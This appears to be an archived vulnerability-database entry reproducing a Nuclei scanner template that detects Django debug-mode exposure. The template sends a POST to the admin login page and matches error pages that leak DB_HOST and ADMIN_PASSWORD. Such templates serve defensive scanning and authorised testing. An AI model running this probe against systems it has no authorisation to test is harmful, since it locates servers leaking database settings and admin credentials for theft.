---
title: 'django-debug-exposure: Django Debug Exposure'
cve: ''
severity: 高危
type: ''
vendor: django
product: django-debug-exposure
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/django-debug-exposure.yaml
biupoc_url: https://poc.biu.life/ti/oH-JoKmlAErnajsd-Bh8XwIOmqETnkY6Vj0ZpDTN6HGTzdsn68RQIM4uB4W0tMP05Jw-i4G9vpw3
references:
- https://blog.vidocsecurity.com/blog/escalation-of-debug-mode-in-django
- https://www.tenable.com/plugins/was/114269
- https://www.acunetix.com/vulnerabilities/web/django-debug-mode-enabled/
- https://github.com/geeknik/the-nuclei-templates/blob/main/django-debug.yaml
- https://github.com/JoshMorrison99/my-nuceli-templates/blob/main/django-debug-exposure-csrf.yaml
- https://github.com/JoshMorrison99/my-nuceli-templates/blob/main/django-debug-exposed-404.yaml
- https://beaglesecurity.com/blog/vulnerability/django-debug-method-enabled.html
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/django-debug-mode-enabled
- https://github.com/Sechunt3r/mix_templates/blob/main/django-debug-exposure.yaml
- https://hackerone.com/reports/2078707
---

# django-debug-exposure: Django Debug Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oH-JoKmlAErnajsd-Bh8XwIOmqETnkY6Vj0ZpDTN6HGTzdsn68RQIM4uB4W0tMP05Jw-i4G9vpw3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：django-debug-exposure
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Django debug mode enabled exposes internal information.

## PoC

```yaml
id: django-debug-exposure

info:
  name: Django Debug Exposure
  author: geeknik
  severity: high
  description: Django debug mode enabled exposes internal information.
  reference:
    - https://twitter.com/Alra3ees/status/1397660633928286208
  metadata:
    max-request: 1
  tags: django,exposure,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/admin/login/?next=/admin/"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 500

      - type: word
        part: body
        words:
          - "DB_HOST"
          - "DB_NAME"
          - "DJANGO"
          - "ADMIN_PASSWORD"
        condition: and
# digest: 4b0a0048304602210099fc520723bbf72c75d6f36c89b9a5f497567410daa64cc34464276a02bbac73022100bb9e7b175895be06e6a85684fe75e4df684f15d7df10fad615f55e4777211e3b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_django-debug-exposure-django-debug-exposure.yaml`](../../pocs/2025/2025_django-debug-exposure-django-debug-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/django-debug-exposure.yaml
- https://blog.vidocsecurity.com/blog/escalation-of-debug-mode-in-django
- https://www.tenable.com/plugins/was/114269
- https://www.acunetix.com/vulnerabilities/web/django-debug-mode-enabled/
- https://github.com/geeknik/the-nuclei-templates/blob/main/django-debug.yaml
- https://github.com/JoshMorrison99/my-nuceli-templates/blob/main/django-debug-exposure-csrf.yaml
- https://github.com/JoshMorrison99/my-nuceli-templates/blob/main/django-debug-exposed-404.yaml
- https://beaglesecurity.com/blog/vulnerability/django-debug-method-enabled.html
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/django-debug-mode-enabled
- https://github.com/Sechunt3r/mix_templates/blob/main/django-debug-exposure.yaml
- https://hackerone.com/reports/2078707
